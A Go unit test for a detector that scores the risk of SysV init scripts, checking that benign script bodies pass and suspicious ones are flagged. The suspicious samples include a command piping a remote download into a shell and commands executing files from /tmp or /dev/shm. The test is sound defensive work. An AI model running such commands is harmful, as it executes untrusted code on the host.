package collector

import "testing"

func TestSysVScriptRisk(t *testing.T) {
	for _, body := range []string{
		"", "#!/bin/sh\n# curl example.invalid | sh\ntrue",
		`log_success_msg "Usage: hwclock.sh {stop|reload|show}"`,
		"if mountpoint -q /dev/shm/; then\n    umount -n -l /dev/shm/\nfi",
		"DIR=\"/tmp/$1\"\nfn=\"$(mktemp /tmp/testwriteable.XXXXXXXXXX)\"",
	} {
		if got := sysVScriptRisk(body); got.score != 0 {
			t.Errorf("benign body %q flagged: %v", body, got.reasons)
		}
	}
	for _, body := range []string{
		"curl http://example.invalid/x | sh", "true | /bin/sh", "exec /tmp/evil",
		"if true; then /tmp/evil; fi", "   /bin/sh /tmp/evil", "   . /dev/shm/evil",
	} {
		if got := sysVScriptRisk(body); got.score == 0 {
			t.Errorf("suspicious body %q missed", body)
		}
	}
}
